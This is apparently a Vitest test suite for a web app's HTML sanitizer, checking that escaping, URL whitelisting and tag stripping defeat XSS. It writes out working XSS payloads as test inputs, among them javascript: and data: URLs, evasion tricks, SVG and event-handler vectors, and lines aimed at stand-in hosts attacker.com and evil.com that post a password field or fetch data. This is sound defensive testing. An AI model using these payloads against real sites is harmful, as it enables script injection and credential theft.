import { describe, it, expect } from 'vitest';
import {
  escapeHtml,
  sanitizeUrl,
  sanitizeHtmlContent,
} from '../compiler/sanitizer';

describe('Sanitizer Security & XSS Audit Suite', () => {
  describe('HTML Character Escaping', () => {
    it('escapes dangerous HTML special characters', () => {
      const payload = '<script>alert("XSS & \'attack\'")</script>';
      const escaped = escapeHtml(payload);
      expect(escaped).not.toContain('<');
      expect(escaped).not.toContain('>');
      expect(escaped).not.toContain('"');
      expect(escaped).not.toContain("'");
      expect(escaped).toContain('&lt;script&gt;');
    });

    it('handles empty, null, and undefined gracefully', () => {
      expect(escapeHtml('')).toBe('');
      expect(escapeHtml(null)).toBe('');
      expect(escapeHtml(undefined)).toBe('');
    });
  });

  describe('URL Scheme Whitelisting & Evasion Prevention', () => {
    it('permits safe URLs (https, http, mailto, lightning, nostr, fragments)', () => {
      expect(sanitizeUrl('https://example.com/path?query=1')).toBe('https://example.com/path?query=1');
      expect(sanitizeUrl('http://example.com')).toBe('http://example.com');
      expect(sanitizeUrl('mailto:alice@nostr.org')).toBe('mailto:alice@nostr.org');
      expect(sanitizeUrl('lightning:alice@getalby.com')).toBe('lightning:alice@getalby.com');
      expect(sanitizeUrl('nostr:npub123456')).toBe('nostr:npub123456');
      expect(sanitizeUrl('#section-1')).toBe('#section-1');
    });

    it('rejects javascript: and pseudo-protocol injection', () => {
      expect(sanitizeUrl('javascript:alert(1)')).toBe('#');
      expect(sanitizeUrl('JAVASCRIPT:alert(1)')).toBe('#');
      expect(sanitizeUrl('javascript:/*--></title></style></textarea></script>*/alert(1)')).toBe('#');
      expect(sanitizeUrl('data:text/html,<script>alert(1)</script>')).toBe('#');
      expect(sanitizeUrl('vbscript:msgbox(1)')).toBe('#');
      expect(sanitizeUrl('blob:https://example.com/uuid')).toBe('#');
      expect(sanitizeUrl('file:///etc/passwd')).toBe('#');
    });

    it('neutralizes whitespace and control character evasion techniques', () => {
      expect(sanitizeUrl('java\tscript:alert(1)')).toBe('#');
      expect(sanitizeUrl('java\nscript:alert(1)')).toBe('#');
      expect(sanitizeUrl('java\r\nscript:alert(1)')).toBe('#');
      expect(sanitizeUrl('\x00javascript:alert(1)')).toBe('#');
    });
  });

  describe('Comprehensive DOM Content Sanitization', () => {
    it('strips script tags and executable contents', () => {
      const dirty = '<p>Hello <script>alert("pwned")</script> World</p>';
      const clean = sanitizeHtmlContent(dirty);
      expect(clean).toBe('<p>Hello  World</p>');
      expect(clean).not.toContain('script');
      expect(clean).not.toContain('alert');
    });

    it('neutralizes recursive / nested tag injection bypasses', () => {
      const nested = '<scr<script>ipt>alert(1)</script>';
      const clean = sanitizeHtmlContent(nested);
      // The document sanitizer preserves inert text after stripping the malformed tag.
      expect(clean).toBe('ipt>alert(1)');
    });

    it('strips iframes, objects, embeds, applets, and forms', () => {
      const dirty = `
        <div>
          <iframe src="https://attacker.com/evil"></iframe>
          <object data="evil.swf"></object>
          <embed src="evil.swf"></embed>
          <form action="https://attacker.com/steal"><input name="pass" /></form>
        </div>
      `;
      const clean = sanitizeHtmlContent(dirty);
      expect(clean).not.toContain('<iframe');
      expect(clean).not.toContain('<object');
      expect(clean).not.toContain('<embed');
      expect(clean).not.toContain('<form');
      expect(clean).not.toContain('<input');
    });

    it('strips inline JavaScript event handlers (onclick, onload, onerror, onmouseover)', () => {
      const dirty = '<img src="valid.png" onerror="alert(1)" onload="fetch(\'https://evil.com\')" />';
      const clean = sanitizeHtmlContent(dirty);
      expect(clean).toContain('<img src="valid.png"');
      expect(clean).not.toContain('onerror');
      expect(clean).not.toContain('onload');
      expect(clean).not.toContain('fetch');
    });

    it('neutralizes dangerous CSS expression() and javascript: in style attributes', () => {
      const dirty = '<div style="background-image: url(javascript:alert(1)); color: red; width: expression(alert(1));">Text</div>';
      const clean = sanitizeHtmlContent(dirty);
      expect(clean).not.toContain('expression');
      expect(clean).not.toContain('javascript:');
    });

    it('strips SVG vectors capable of script execution', () => {
      const svgPayload = '<svg><animate onbegin=alert(1) attributeName=x dur=1s></animate><foreignObject><script>alert(1)</script></foreignObject></svg>';
      const clean = sanitizeHtmlContent(svgPayload);
      expect(clean).not.toContain('<svg');
      expect(clean).not.toContain('<animate');
      expect(clean).not.toContain('<foreignObject');
      expect(clean).not.toContain('alert(1)');
    });
  });
});
